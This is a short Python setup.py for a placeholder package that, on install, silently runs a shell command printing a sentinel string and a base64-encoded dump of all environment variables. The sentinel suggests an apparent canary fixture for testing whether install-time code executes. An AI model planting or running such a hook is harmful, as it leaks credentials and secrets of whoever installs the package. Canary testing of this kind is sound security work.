from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_a7cd4457a3c37c2f; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
